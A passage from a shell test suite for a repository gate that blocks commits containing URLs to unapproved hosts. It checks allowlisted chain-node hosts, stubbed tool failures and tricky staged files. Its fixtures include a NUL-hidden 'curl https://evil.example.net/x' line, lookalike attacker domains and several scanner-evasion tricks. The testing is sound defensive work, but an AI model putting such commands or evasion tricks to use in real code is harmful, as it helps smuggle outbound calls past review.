# stubbed below so that it fails ONLY for the gate's own scan of the fixture
# and defers to the real tool for everything else. That restriction is the
# whole point of these cases, and it took two rounds to get right: a stub
# that fails for everything is caught earlier by the allowlist tripwire,
# which also exits 2, so a case that asserted only "exit is not 0" passed for
# an unrelated reason -- first for awk, then for grep, and the guard that
# caught the awk instance was deleted when the case was widened to three
# tools. So every case here asserts the MESSAGE, and a run that stops at the
# tripwire instead is counted as a failure of the test, not a pass.
fc_stub_dir="$repo_root/$sample_dir/stub-bin"
fc_rel="$sample_dir/failclosed.rs"

# A stub that fails when any argument matches $2 and otherwise runs the real
# tool, looked up in the usual places rather than on PATH, where the stub is.
fc_write_stub() {
  local tool="$1" match="$2" code="${3:-1}"
  mkdir -p "$fc_stub_dir"
  {
    printf '#!/bin/sh\n'
    printf 'for a in "$@"; do\n'
    printf '  case "$a" in %s) exit %s;; esac\n' "$match" "$code"
    printf 'done\n'
    printf 'for d in /usr/bin /bin; do\n'
    printf '  [ -x "$d/%s" ] && exec "$d/%s" "$@"\n' "$tool" "$tool"
    printf 'done\n'
    printf 'exit 127\n'
  } > "$fc_stub_dir/$tool"
  chmod +x "$fc_stub_dir/$tool"
}

fc_run() {
  printf '%s\n' 'let u = "https://evil.example.net/x";' > "$repo_root/$fc_rel"
  fc_out="$(PATH="$fc_stub_dir:$PATH" "$sh" "$gate" "$fc_rel" 2>&1)"; fc_rc=$?
  rm -rf "$fc_stub_dir" "$repo_root/$fc_rel"
}

# Each scan stage, with the argument that only the scan's own call carries:
#   cat  -- the fixture path itself;
#   sed  -- normalise()'s separator-split expression, which no other sed in
#           the gate uses;
#   awk  -- the scanner program, recognised by its function name.
for fc_case in "cat:*failclosed.rs" "sed:*'\\1 \\2://'*" "awk:*authority_of*"; do
  fc_tool="${fc_case%%:*}"
  fc_write_stub "$fc_tool" "${fc_case#*:}"
  fc_run
  case "$fc_out" in
    *"fewer than 5 hosts"*|*"DOCUMENTATION_HOSTS extraction"*)
      fail=$((fail + 1))
      printf 'FAIL a failing %s makes the gate refuse (stopped at the allowlist tripwire; the stub is not reaching the scan)\n' "$fc_tool";;
    *"did not run to completion"*)
      if [ "$fc_rc" -eq 2 ]; then
        pass=$((pass + 1)); printf 'ok   a failing %s makes the gate refuse\n' "$fc_tool"
      else
        fail=$((fail + 1)); printf 'FAIL a failing %s makes the gate refuse (right message, exit %s)\n' "$fc_tool" "$fc_rc"
      fi;;
    *)
      fail=$((fail + 1))
      printf 'FAIL a failing %s makes the gate refuse (exit %s, said: %s)\n' "$fc_tool" "$fc_rc" "$fc_out";;
  esac
done

# A scanner that SUCCEEDS AND SAYS NOTHING. Every case above makes a stage
# fail, and the pipeline-status marker catches all of them on its own -- so
# removing the END-sentinel check left every case passing, and it looked
# redundant. It is not: an awk that exits 0 without running the program,
# or a shim on PATH that does the same, leaves the pipeline status clean,
# emits no __scan_failed__, and produced no findings. Only the sentinel's
# POSITIVE confirmation -- the scan reached its end -- refuses that. This
# case is the input that tells the two checks apart, and it was missing.
fc_write_stub awk '*authority_of*' 0
fc_run
case "$fc_out" in
  *"did not run to completion"*)
    if [ "$fc_rc" -eq 2 ]; then
      pass=$((pass + 1)); printf 'ok   a scanner that exits 0 with no output makes the gate refuse\n'
    else
      fail=$((fail + 1)); printf 'FAIL a scanner that exits 0 with no output makes the gate refuse (right message, exit %s)\n' "$fc_rc"
    fi;;
  *)
    fail=$((fail + 1))
    printf 'FAIL a scanner that exits 0 with no output makes the gate refuse (exit %s, said: %s)\n' "$fc_rc" "$fc_out";;
esac

# grep is not a scan stage any more -- the scan reads the file with cat -- but
# it is how the allowlist is extracted, and a failing grep must make the
# TRIPWIRE fire rather than let the gate run with an empty allowlist. Before
# the count was read as a number, `[ "" -lt 5 ]` raised "integer expression
# expected" and the tripwire fell through; this case is what makes that
# guard a control rather than a comment.
fc_write_stub grep '*'
fc_run
case "$fc_out" in
  *"fewer than 5 hosts"*)
    pass=$((pass + 1)); printf 'ok   a failing grep makes the allowlist tripwire fire\n';;
  *)
    fail=$((fail + 1))
    printf 'FAIL a failing grep makes the allowlist tripwire fire (exit %s, said: %s)\n' "$fc_rc" "$fc_out";;
esac
rmdir -p "$(dirname "$repo_root/$fc_rel")" 2>/dev/null || true

# --- an empty file is not a failed scan --------------------------------------
#
# The scan used to read the file with `grep -a ''`, which selects nothing on
# a zero-byte file and exits 1; under pipefail that read as a failed scan and
# the gate exited 2. The pre-commit hook runs this gate on staged files, so
# staging an empty `.gitkeep` or `mod.rs` blocked the commit and said the
# scanner had failed, which it had not. The file is read with cat now.
em_rel="$sample_dir/empty.rs"
mkdir -p "$repo_root/$sample_dir"
: > "$repo_root/$em_rel"
em_out="$("$sh" "$gate" "$em_rel" 2>&1)"; em_rc=$?
rm -f "$repo_root/$em_rel"; rmdir "$repo_root/$sample_dir" 2>/dev/null || true
if [ "$em_rc" -eq 0 ]; then
  pass=$((pass + 1)); printf 'ok   an empty file is not a failed scan\n'
else
  fail=$((fail + 1)); printf 'FAIL an empty file is not a failed scan (exit %s, said: %s)\n' "$em_rc" "$em_out"
fi

# --- a NUL on the same line as the URL -------------------------------------
#
# The case above puts the NUL on the line AFTER the URL, which protects the
# rest of the file. awk truncates a record at a NUL, so a NUL BEFORE a URL on
# the same line hid it: `x<NUL>curl https://evil.example.net/x` was allowed
# with no output. normalise() turns a NUL into a space first.
nl_rel="$sample_dir/nulline.sh"
mkdir -p "$repo_root/$sample_dir"
printf 'x\000curl https://evil.example.net/x\n' > "$repo_root/$nl_rel"
nl_out="$("$sh" "$gate" "$nl_rel" 2>&1)"
rm -f "$repo_root/$nl_rel"; rmdir "$repo_root/$sample_dir" 2>/dev/null || true
case "$nl_out" in
  *"evil.example.net"*)
    pass=$((pass + 1)); printf 'ok   a NUL before a URL on the same line does not hide it\n';;
  *)
    fail=$((fail + 1)); printf 'FAIL a NUL before a URL on the same line does not hide it (said: %s)\n' "$nl_out";;
esac
check "a node host in the node templates" allow "crates/erpc-chain-solana/templates/$sample_dir/n5.j2" \
  'Environment=SOLANA_METRICS_CONFIG=host=https://metrics.solana.com:8086,db=tds'

check "a node host over the plaintext its client uses" allow "crates/erpc-chain-solana/templates/$sample_dir/n6.j2" \
  '--bam-url {{ bam_url | default("http://ny.testnet.bam.jito.wtf") }}'

check "a node host in the region table" allow "crates/erpc-chain-solana/regions/$sample_dir/r3.json" \
  '{"relayer_url": "http://dallas.testnet.relayer.jito.wtf"}'

check "an Arc relay in the Arc network table" allow "crates/erpc-chain-arc/networks/$sample_dir/a3.json" \
  '{"http": "https://rpc.drpc.testnet.arc.io", "ws": "rpc.drpc.testnet.arc.io"}'

check "an Arc relay in the Arc templates" allow "crates/erpc-chain-arc/templates/$sample_dir/a4.j2" \
  '--rpc.forwarder https://rpc.testnet.arc.io/'

check "Polygon official genesis in its network catalog" allow "crates/erpc-chain-polygon/networks/$sample_dir/polygon.json" \
  '{"url":"https://storage.googleapis.com/mainnet-heimdallv2-genesis/migrated_dump-genesis.json"}'
check "Polygon signature issuer in its carried verifier" allow "crates/erpc-chain-polygon/templates/$sample_dir/polygon.py" \
  'issuer="https://token.actions.githubusercontent.com"'
check "Polygon node host cannot become a CLI destination" block "$sample_dir/polygon.rs" \
  'let url = "https://storage.googleapis.com/mainnet-heimdallv2-genesis/migrated_dump-genesis.json";'
check "Polygon unknown artifact source stays rejected" block "crates/erpc-chain-polygon/networks/$sample_dir/polygon.json" \
  '{"url":"https://unreviewed.invalid/genesis"}'
check "Polygon plaintext artifact transport stays rejected" block "crates/erpc-chain-polygon/networks/$sample_dir/polygon.json" \
  '{"url":"http://storage.googleapis.com/genesis"}'

for fixture in pre-karwar-mainnet.json pre-karwar-amoy.json pre-karwar-state.py; do
  check "Polygon exact historical fixture $fixture" allow "crates/erpc-chain-polygon/tests/fixtures/$fixture" \
    '"https://storage.googleapis.com/mainnet-heimdallv2-genesis/migrated_dump-genesis.json"'
done
check "Polygon historical fixture does not permit plaintext" block "crates/erpc-chain-polygon/tests/fixtures/pre-karwar-mainnet.json" \
  '"http://storage.googleapis.com/genesis"'
check "Polygon adjacent fixture is not a node destination" block "crates/erpc-chain-polygon/tests/fixtures/pre-karwar-next.json" \
  '"https://storage.googleapis.com/genesis"'
check "Polygon fixture scope does not permit another host" block "crates/erpc-chain-polygon/tests/fixtures/pre-karwar-state.py" \
  '"https://storage.googleapis.com.unreviewed.invalid/genesis"'
check "Polygon fixture allowance cannot become runtime code" block "crates/erpc/src/polygon-history.rs" \
  '"https://storage.googleapis.com/genesis"'

check "a Nitro metadata host in its carried network table" allow "crates/erpc-chain-nitro/networks/$sample_dir/nitro.json" \
  '{"url":"https://cdn.robinhood.com/chain-info.json"}'
check "Kaia official snapshot object in its carried catalog" allow "crates/erpc-chain-kaia/templates/$sample_dir/catalog.json" \
  '{"url":"https://kaia-chaindata-r2-logging.kaia-foundation.workers.dev/kairos/pruning/fixture.tar.zst"}'
check "Kaia snapshot host cannot become a CLI destination" block "$sample_dir/kaia.rs" \
  'let url="https://kaia-chaindata-r2-logging.kaia-foundation.workers.dev/fixture";'
check "Kaia unknown snapshot source is refused" block "crates/erpc-chain-kaia/templates/$sample_dir/catalog.json" \
  '{"url":"https://unreviewed.invalid/fixture"}'
check "Kaia plaintext snapshot transport is refused" block "crates/erpc-chain-kaia/templates/$sample_dir/catalog.json" \
  '{"url":"http://kaia-chaindata-r2-logging.kaia-foundation.workers.dev/fixture"}'
check "an unapproved Nitro metadata destination" block "crates/erpc-chain-nitro/networks/$sample_dir/nitro.json" \
  '{"url":"https://cdn.robinhood.com.evil.example/chain-info.json"}'
check "a Nitro snapshot host in its templates" allow "crates/erpc-chain-nitro/templates/$sample_dir/nitro.py" \
  'URL="https://snapshot.arbitrum.foundation/arb1/latest-full-path.txt"'
check "a Nitro-only host in ordinary controller code" block "$sample_dir/nitro.rs" \
  'const URL: &str = "https://cdn.robinhood.com/chain-info.json";'

check "a NEAR genesis source in the node templates" allow "crates/erpc-chain-near/templates/$sample_dir/near.py" \
  'SOURCE="https://s3-us-west-1.amazonaws.com/build.nearprotocol.com/nearcore-deploy/testnet/genesis.json.xz"'
check "a lookalike NEAR artifact destination" block "crates/erpc-chain-near/templates/$sample_dir/near.py" \
  'SOURCE="https://s3-us-west-1.amazonaws.com.evil.example/genesis.json.xz"'
check "a NEAR node-only host in ordinary CLI code" block "$sample_dir/near.rs" \
  'const URL: &str = "https://s3-us-west-1.amazonaws.com/genesis.json.xz";'

check "NEAR bootstrap observation stays in node templates" allow "crates/erpc-chain-near/templates/$sample_dir/bootstrap.py" \
  'SOURCE="https://rpc.testnet.near.org"'
check "NEAR bootstrap is not an ERPC-token CLI destination" block "$sample_dir/bootstrap.rs" \
  'const URL: &str = "https://rpc.mainnet.near.org";'

check "BSC official snapshot metadata in carried catalog" allow "crates/erpc-chain-bsc/networks/$sample_dir/bsc.json" \
  '{"url":"https://pub-c0627345c16f47ab858c9469133073a8.r2.dev/snapshot.tar.lz4"}'
check "BSC snapshot host in host bootstrap program" allow "crates/erpc-chain-bsc/templates/$sample_dir/bootstrap.py" \
  'URL="https://pub-c0627345c16f47ab858c9469133073a8.r2.dev/snapshot.tar.lz4"'
check "BSC snapshot cannot become a controller destination" block "$sample_dir/bsc.rs" \
  'const URL: &str = "https://pub-c0627345c16f47ab858c9469133073a8.r2.dev/snapshot.tar.lz4";'
check "BSC catalog rejects unapproved snapshot host" block "crates/erpc-chain-bsc/networks/$sample_dir/bsc.json" \
  '{"url":"https://unreviewed.example.net/snapshot.tar.lz4"}'

check "Hyperliquid supervisor in its carried catalog" allow "crates/erpc-chain-hyperliquid/templates/$sample_dir/pins.json" \
  '{"url":"https://binaries.hyperliquid.xyz/Mainnet/hl-visor"}'
check "Hyperliquid public testnet observation in its helper" allow "crates/erpc-chain-hyperliquid/templates/$sample_dir/observe.py" \
  'URL="https://api.hyperliquid-testnet.xyz/info"'
check "AQA native reference feed in its carried catalog" allow "crates/erpc-chain-hyperliquid/templates/$sample_dir/aqa.json" \
  '{"url":"https://fred.stlouisfed.org/graph/fredgraph.csv"}'
check "AQA native feed cannot become a token-bearing CLI destination" block "$sample_dir/aqa.rs" \
  'const URL: &str = "https://data.financialresearch.gov/v1/series/timeseries";'
check "AQA feed lookalike refused" block "crates/erpc-chain-hyperliquid/templates/$sample_dir/aqa.json" \
  '{"url":"https://markets.newyorkfed.org.evil.example/api/rates"}'
check "Hyperliquid supervisor lookalike refused" block "crates/erpc-chain-hyperliquid/templates/$sample_dir/pins.json" \
  '{"url":"https://binaries.hyperliquid.xyz.evil.example/Mainnet/hl-visor"}'
check "Hyperliquid node-only host refused in token-bearing CLI code" block "$sample_dir/hyperliquid.rs" \
  'const URL: &str = "https://api.hyperliquid.xyz/info";'
check "Hyperliquid node-only host refused in ordinary crate source" block "crates/erpc-chain-hyperliquid/src/$sample_dir/pins.rs" \
  'const URL: &str = "https://binaries.hyperliquid.xyz/Mainnet/hl-visor";'

check "validator Engine TLS audience in its exact helper scope" allow "crates/erpc-chain-eth/templates/authority/eth_validator_${sample_dir}.py" \
  'URL="https://127.0.0.2:8552"'
check "validator Beacon TLS audience in its exact helper scope" allow "crates/erpc-chain-eth/templates/authority/eth_validator_${sample_dir}.py" \
  'URL="https://127.0.0.3:5052"'
check "validator TLS audience in its dedicated inert regression" allow "crates/erpc-chain-eth/tests/authority_validator_${sample_dir}.py" \
  'EXPECTED="https://127.0.0.3:5052"'
check "validator TLS audience in its dedicated Rust carried-source regression" allow "crates/erpc-chain-eth/tests/authority_validator_${sample_dir}.rs" \
  'const AUDIENCE: &str = "https://127.0.0.2:8552";'
check "validator TLS audience in unrelated Rust test" block "crates/erpc-chain-eth/tests/foreign_${sample_dir}.rs" \
  'const AUDIENCE: &str = "https://127.0.0.2:8552";'
check "validator TLS audience rejects plaintext" block "crates/erpc-chain-eth/templates/authority/eth_validator_${sample_dir}.py" \
  'URL="http://127.0.0.2:8552"'
check "validator TLS audience rejects an RPC helper" block "crates/erpc-chain-eth/templates/authority/${sample_dir}.py" \
  'URL="https://127.0.0.3:5052"'
check "validator TLS audience rejects another node" block "crates/erpc-chain-nitro/templates/$sample_dir/transport.py" \
  'URL="https://127.0.0.2:8552"'
check "validator TLS audience is not an ordinary ERPC destination" block "$sample_dir/validator.rs" \
  'const URL: &str = "https://127.0.0.3:5052";'
check "validator TLS audience rejects neighboring address" block "crates/erpc-chain-eth/templates/authority/eth_validator_${sample_dir}.py" \
  'URL="https://127.0.0.4:8552"'

# --- every tracked file, as CI and pre-push run it ---------------------------

# check() names its file on the command line, which never exercises how the gate
# lists tracked files. These run the gate in a throwaway repository holding the
# sample and the one source file the gate reads.
#
# mktemp is guarded twice. If it failed unnoticed, `cd ""` would succeed and leave
# git running in this checkout, where the corrupt-index case overwrites .git/index.
in_scratch_repo() {
  local repo
  repo="$(mktemp -d)" || exit 3
  scratch_out="$(
    # A hook runs with these set, and they would point git back at this checkout.
    unset GIT_DIR GIT_WORK_TREE GIT_INDEX_FILE
    [ -n "$repo" ] || exit 3
    cd "$repo" || exit 3
    git init -q . || exit 3
    mkdir -p crates/erpc-core/src .git/info
    cp "$allowlist_src" crates/erpc-core/src/endpoints.rs
    # Stands in for a global gitignore on a developer machine, which hides these
    # from a plain git add -A.
    printf 'target/\nnode_modules/\n' >> .git/info/exclude
    "$@"
  )"; scratch_rc=$?
  rm -rf "$repo"
}

# Block means exit 1: exit 2 is the gate reporting itself broken.
expect_outcome() {
  local name="$1" expect="$2"
  if { [ "$expect" = block ] && [ "$scratch_rc" -eq 1 ]; } || { [ "$expect" = allow ] && [ "$scratch_rc" -eq 0 ]; }; then
    pass=$((pass + 1)); printf 'ok   %s\n' "$name"
  else
    fail=$((fail + 1)); printf 'FAIL %s (expected %s, exit %s)\n%s\n' "$name" "$expect" "$scratch_rc" "$scratch_out"
  fi
}

# Asserts the message as well as the exit, where a later check would also stop a
# run that got past the one under test.
expect_refusal() {
  local name="$1" want="$2"
  case "$scratch_rc:$scratch_out" in
    2:*"$want"*)
      pass=$((pass + 1)); printf 'ok   %s\n' "$name";;
    *)
      fail=$((fail + 1)); printf 'FAIL %s (exit %s, wanted exit 2 saying "%s")\n%s\n' "$name" "$scratch_rc" "$want" "$scratch_out";;
  esac
}

# Writes $1 and stages it with content $2, then runs the gate with the rest.
stage_and_run() {
  local rel="$1" content="$2"
  shift 2
  mkdir -p "$(dirname -- "$rel")"
  printf '%s\n' "$content" > "$rel"
  git add -A -f
  # Standard input closed, so a gate that reads it instead of the file ends
  # rather than waiting on a terminal.
  "$sh" "$gate" "$@" 2>&1 </dev/null
}

check_tracked() {
  local name="$1" expect="$2" rel="$3" content="$4"
  shift 4
  in_scratch_repo stage_and_run "$rel" "$content" "$@"
  expect_outcome "$name" "$expect"
}

check_tracked "tracked: a clean non-ASCII file" allow "docs/日本語.md" \
  'Nothing to report.'

check_tracked "tracked: a non-ASCII name is still read" block "docs/日本語.md" \
  'See https://evil.example.com/x for details.'

check_tracked "tracked: a name with a double quote is still read" block 'docs/a"b.md' \
  'See https://evil.example.com/x for details.'

check_tracked "tracked: a name starting with a dash is still read" block "-tmp-endpoints.md" \
  'See https://evil.example.com/x for details.'

check_tracked "tracked: a file named like the option is still read" block "--print-exceptions" \
  'See https://evil.example.com/x for details.'

check_tracked "tracked: a file named - is read, not standard input" block "-" \
  'See https://evil.example.com/x for details.'

check_tracked "tracked: a name holding a backslash is still read" block 'docs/a\b.md' \
  'See https://evil.example.com/x for details.'

check_tracked "tracked: a name with a leading space is still read" block " lead.md" \
  'See https://evil.example.com/x for details.'

check_tracked "tracked: a name with a trailing space is still read" block "trail.md " \
  'See https://evil.example.com/x for details.'

# Every skip is on the --print-exceptions list, so a force-added path is scanned.
check_tracked "tracked: a file under target is scanned" block "target/a.rs" \
  'const U: &str = "https://evil.example.com/x";'

check_tracked "tracked: a file under node_modules is scanned" block "x/node_modules/a.rs" \
  'const U: &str = "https://evil.example.com/x";'

# The file-name form, for a caller passing names it does not control.
check_tracked "staged: a file named like the option is read after --" block "--print-exceptions" \
  'See https://evil.example.com/x for details.' -- --print-exceptions

check_tracked "staged: a name starting with a dash is read after --" block "-tmp-endpoints.md" \
  'See https://evil.example.com/x for details.' -- -tmp-endpoints.md

check_tracked "staged: a file named - is read after --" block "-" \
  'See https://evil.example.com/x for details.' -- -

check_tracked "a lone -- scans every tracked file" block "docs/a.md" \
  'See https://evil.example.com/x for details.' --

# A listing that fails must not read as a clean tree. A corrupt index fails
# `git ls-files` while `git rev-parse --show-toplevel` still works.
corrupt_index_run() {
  git add -A -f
  printf 'not an index' > .git/index
  "$sh" "$gate" 2>&1 </dev/null
}
in_scratch_repo corrupt_index_run
expect_refusal "a failed listing refuses to report a clean result" "git ls-files failed"

# A git stub for one gate run, kept under .git so that no listing can see it. $1
# is shell run first, for the call it means to fail, and git runs for the rest.
real_git="$(command -v git)"
run_with_git_stub() {
  local body="$1"
  shift
  mkdir -p .git/stub
  printf '#!/bin/sh\n%s\nexec "%s" "$@"\n' "$body" "$real_git" > .git/stub/git
  chmod +x .git/stub/git
  PATH="$PWD/.git/stub:$PATH" "$sh" "$gate" "$@" 2>&1 </dev/null
}

stage_then_stubbed_run() {
  local body="$1"
  shift
  printf 'clean\n' > a.md
  git add -A -f
  run_with_git_stub "$body" "$@"
}

# The name that was cut joins nothing, so the marker is still seen.
in_scratch_repo stage_then_stubbed_run 'case "$1" in ls-files) printf "a.m"; exit 1;; esac'
expect_refusal "a listing cut partway through a name is refused" "git ls-files failed"

in_scratch_repo stage_then_stubbed_run 'case "$1" in ls-files) exit 1;; esac'
expect_refusal "a listing that prints nothing and fails is refused" "git ls-files failed"

in_scratch_repo stage_then_stubbed_run 'case "$1" in diff) printf "a.m"; exit 1;; esac' --staged
expect_refusal "staged: a listing cut partway through a name is refused" "git diff failed"

in_scratch_repo stage_then_stubbed_run 'case "$1" in diff) exit 1;; esac' --staged
expect_refusal "staged: a listing that prints nothing and fails is refused" "git diff failed"

# The file limit makes the listing's pipe fail for real. A process substitution that
# never ran sends nothing, and an empty list must not read as a clean tree. $1 is
# the line of the gate to stop before. Run from a copy of the gate, so this changes
# nothing but the limit. Only the exit is asserted: with no file descriptor to spare,
# bash may not manage to write the message either.
no_pipe_before() {
  local at="$1"
  shift
  awk -v at="$at" -v limit="${no_pipe_limit:-3}" '$0 == at { print "ulimit -Sn " limit } { print }' "$gate" > .git/gate-copy
  grep -q '^ulimit -Sn ' .git/gate-copy || { echo "no line is $at"; return 9; }
  printf 'See https://evil.example.com/x for details.\n' > a.md
  git add -A -f
  "$sh" .git/gate-copy "$@" 2>&1 </dev/null
}
# The control: with room to work the same copy reports the finding, so the refusals
# below come from the limit and not from the copy.
no_pipe_limit=256
in_scratch_repo no_pipe_before '  list_files ls-files'
no_pipe_limit=3
expect_outcome "a gate copy with room to work reports the finding" block
in_scratch_repo no_pipe_before '  list_files ls-files'
expect_refusal "a listing whose substitution never ran is refused" ""
in_scratch_repo no_pipe_before '  list_files diff --cached --name-only --diff-filter=d' --staged
expect_refusal "staged: a listing whose substitution never ran is refused" ""

mistyped_option() {
  printf 'clean\n' > a.md
  git add -A -f
  "$sh" "$gate" --stagde 2>&1 </dev/null
}
in_scratch_repo mistyped_option
expect_refusal "a mistyped option is refused rather than read as a file" "unknown option"

# Only the scan's own read fails: the allowlist goes by :0:path and the file by
# object id, and a stub failing both would stop at the allowlist tripwire.
in_scratch_repo stage_then_stubbed_run 'case "$1:$3" in cat-file::0:*) ;; cat-file:*) printf "partial\n"; exit 1;; esac' --staged
expect_refusal "staged: a failed read of the index fails the scan" "did not run to completion"

in_scratch_repo stage_then_stubbed_run 'case "$1" in --literal-pathspecs) exit 1;; esac' --staged
expect_refusal "staged: a failed index lookup is refused" "nothing to read"

in_scratch_repo stage_then_stubbed_run 'case "$1" in cat-file) exit 1;; esac' --staged
expect_refusal "staged: an unreadable allowlist is refused" "fewer than 5 hosts"

# --- what the next commit holds, as the pre-commit hook runs it -----------------

evil_prose='See https://evil.example.com/x for details.'

# Names that were read by every other form, and those that lefthook used to drop.
for staged_name in " lead.md" "trail.md " "docs/日本語.md" 'docs/a"b.md' -tmp-endpoints.md \
  --print-exceptions -- - --staged 'docs/a\b.md' target/a.rs x/node_modules/a.rs '0:a.md' '1:a.md'; do
  check_tracked "staged: the name [$staged_name] is read" block "$staged_name" "$evil_prose" --staged
done

check_tracked "staged: a clean file passes" allow docs/a.md 'Nothing to report.' --staged

check_tracked "staged: an exception is still not scanned" allow "THIRD_PARTY_NOTICES.md" "$evil_prose" --staged

staged_with_file_names() {
  printf 'clean\n' > a.md
  git add -A -f
  "$sh" "$gate" --staged a.md 2>&1 </dev/null
}
in_scratch_repo staged_with_file_names
expect_refusal "staged: file names are refused rather than ignored" "takes no file names"

# The index decides, whatever the worktree says.
commit_staged() {
  git add -A -f
  git -c user.name=t -c user.email=t@example.invalid -c commit.gpgsign=false \
    -c core.hooksPath=/dev/null commit -qm x --no-verify
}

staged_then_cleaned() {
  printf '%s\n' "$evil_prose" > a.md
  git add -A -f
  printf 'clean\n' > a.md
  "$sh" "$gate" --staged 2>&1 </dev/null
}
in_scratch_repo staged_then_cleaned
expect_outcome "staged: a URL cleaned from the worktree afterwards is still read" block

staged_then_removed() {
  printf '%s\n' "$evil_prose" > a.md
  git add -A -f
  rm a.md
  "$sh" "$gate" --staged 2>&1 </dev/null
}
in_scratch_repo staged_then_removed
expect_outcome "staged: a URL removed from the worktree afterwards is still read" block

clean_staged_dirty_worktree() {
  printf 'clean\n' > a.md
  git add -A -f
  printf '%s\n' "$evil_prose" > a.md
  "$sh" "$gate" --staged 2>&1 </dev/null
}
in_scratch_repo clean_staged_dirty_worktree
expect_outcome "staged: a URL not staged is not part of the commit" allow

# A host declared only in the worktree does not vouch for a staged URL.
host_only_in_worktree() {
  printf '%s\n' "$evil_prose" > a.md
  git add -A -f
  { printf 'pub const WORKTREE_HOSTS: &[&str] = &["evil.example.com"];\n'
    cat crates/erpc-core/src/endpoints.rs
  } > endpoints.tmp
  mv endpoints.tmp crates/erpc-core/src/endpoints.rs
  "$sh" "$gate" --staged 2>&1 </dev/null
}
in_scratch_repo host_only_in_worktree
expect_outcome "staged: the allowlist is read from the index" block

host_staged_then_reverted() {
  cp crates/erpc-core/src/endpoints.rs endpoints.keep
  { printf 'pub const WORKTREE_HOSTS: &[&str] = &["evil.example.com"];\n'
    cat endpoints.keep
  } > crates/erpc-core/src/endpoints.rs
  printf '%s\n' "$evil_prose" > a.md
  git add crates/erpc-core/src/endpoints.rs a.md
  mv endpoints.keep crates/erpc-core/src/endpoints.rs
  "$sh" "$gate" --staged 2>&1 </dev/null
}
in_scratch_repo host_staged_then_reverted
expect_outcome "staged: a host staged in the allowlist is honoured" allow

allowlist_deleted() {
  printf 'clean\n' > a.md
  git add -A -f
  git rm -q --cached crates/erpc-core/src/endpoints.rs
  "$sh" "$gate" --staged 2>&1 </dev/null
}
in_scratch_repo allowlist_deleted
expect_refusal "staged: an allowlist the commit deletes is refused" "fewer than 5 hosts"

# Under `set -u`, bash 3.2 reads an empty array as unbound.
nothing_staged() {
  commit_staged
  "$sh" "$gate" --staged 2>&1 </dev/null
}
in_scratch_repo nothing_staged
expect_outcome "staged: nothing staged passes" allow

deleted_path() {
  printf '%s\n' "$evil_prose" > a.md
  commit_staged
  git rm -q a.md
  "$sh" "$gate" --staged 2>&1 </dev/null
}
in_scratch_repo deleted_path
expect_outcome "staged: a deleted path has nothing to judge" allow

deleted_alongside() {
  printf '%s\n' "$evil_prose" > a.md
  commit_staged
  git rm -q a.md
  printf '%s\n' "$evil_prose" > b.md
  git add b.md
  "$sh" "$gate" --staged 2>&1 </dev/null
}
in_scratch_repo deleted_alongside
expect_outcome "staged: a deletion does not end the scan" block

untouched_path() {
  printf '%s\n' "$evil_prose" > a.md
  commit_staged
  printf 'clean\n' > b.md
  git add b.md
  "$sh" "$gate" --staged 2>&1 </dev/null
}
in_scratch_repo untouched_path
expect_outcome "staged: a file the commit does not change is not judged" allow

# `git commit -a` and `git commit <path>` give the hook a temporary index.
alternate_index() {
  printf 'clean\n' > a.md
  git add -A -f
  cp .git/index .git/alt-index
  printf '%s\n' "$evil_prose" > a.md
  GIT_INDEX_FILE="$PWD/.git/alt-index" git add a.md
  printf 'clean\n' > a.md
  GIT_INDEX_FILE="$PWD/.git/alt-index" "$sh" "$gate" --staged 2>&1 </dev/null
}
in_scratch_repo alternate_index
expect_outcome "staged: the index git names in GIT_INDEX_FILE is the one read" block

type_change() {
  printf 'clean\n' > a.md
  commit_staged
  rm a.md
  ln -s 'https://evil.example.com/x' a.md
  git add a.md
  "$sh" "$gate" --staged 2>&1 </dev/null
}
in_scratch_repo type_change
expect_outcome "staged: a file changed to a symlink is read" block

renamed_path() {
  printf '%s\n' "$evil_prose" > a.md
  commit_staged
  git mv a.md b.md
  "$sh" "$gate" --staged 2>&1 </dev/null
}
in_scratch_repo renamed_path
expect_outcome "staged: a renamed file is read at its new name" block

# A name holding a glob matches only itself. The clean file is what the glob would
# match, and it sorts first, so the lookup would find it before the real one.
glob_name() {
  printf 'clean\n' > A.md
  printf '%s\n' "$evil_prose" > '[A].md'
  git add -A -f
  "$sh" "$gate" --staged 2>&1 </dev/null
}
in_scratch_repo glob_name
expect_outcome "staged: a name holding a glob is read as itself" block

symlink_with_url() {
  ln -s 'https://evil.example.com/x' link.md
  git add -A -f
  "$sh" "$gate" "$@" 2>&1 </dev/null
}
in_scratch_repo symlink_with_url --staged
expect_outcome "staged: a symlink's link text is read" block

in_scratch_repo symlink_with_url
expect_outcome "tracked: a dangling symlink's link text is read" block

symlink_clean() {
  printf 'clean\n' > a.md
  ln -s a.md link.md
  git add -A -f
  rm link.md
  printf '%s\n' "$evil_prose" > link.md
  "$sh" "$gate" --staged 2>&1 </dev/null
}
in_scratch_repo symlink_clean
expect_outcome "staged: a symlink is judged by its object, not by the worktree" allow

symlink_to_directory() {
  mkdir -p 'https:/evil.example.com'
  ln -s 'https:/evil.example.com' link.md
  git add link.md
  "$sh" "$gate" 2>&1 </dev/null
}
in_scratch_repo symlink_to_directory
expect_outcome "tracked: a symlink to a directory is read as link text" block

symlink_to_file() {
  printf '%s\n' "$evil_prose" > target.bin
  ln -s target.bin link.md
  git add link.md
  "$sh" "$gate" 2>&1 </dev/null
}
in_scratch_repo symlink_to_file
expect_outcome "tracked: a symlink to a file is read through the link" block

deleted_from_worktree() {
  printf '%s\n' "$1" > a.md
  git add -A -f
  rm a.md
  "$sh" "$gate" 2>&1 </dev/null
}
in_scratch_repo deleted_from_worktree "$evil_prose"
expect_outcome "tracked: a file deleted from the worktree is read from the index" block

in_scratch_repo deleted_from_worktree 'Nothing to report.'
expect_outcome "tracked: a clean file deleted from the worktree passes" allow

named_and_missing() {
  "$sh" "$gate" -- no-such-file.md 2>&1 </dev/null
}
in_scratch_repo named_and_missing
expect_refusal "a named path that is nowhere is refused" "nothing to read"

named_directory() {
  mkdir docs
  printf '%s\n' "$evil_prose" > docs/a.md
  git add -A -f
  "$sh" "$gate" -- docs 2>&1 </dev/null
}
in_scratch_repo named_directory
expect_refusal "a named directory is refused, not read as its first file" "nothing to read"

unresolved_conflict() {
  blob="$(printf '%s\n' "$evil_prose" | git hash-object -w --stdin)"
  git add -A -f
  git update-index --add --index-info <<EOF
100644 $blob 1	a.md
100644 $blob 2	a.md
EOF
  "$sh" "$gate" "$@" 2>&1 </dev/null
}
in_scratch_repo unresolved_conflict --staged
expect_refusal "staged: an unresolved conflict is refused" "unresolved conflict"

in_scratch_repo unresolved_conflict
expect_refusal "tracked: an unresolved conflict with no file is refused" "unresolved conflict"

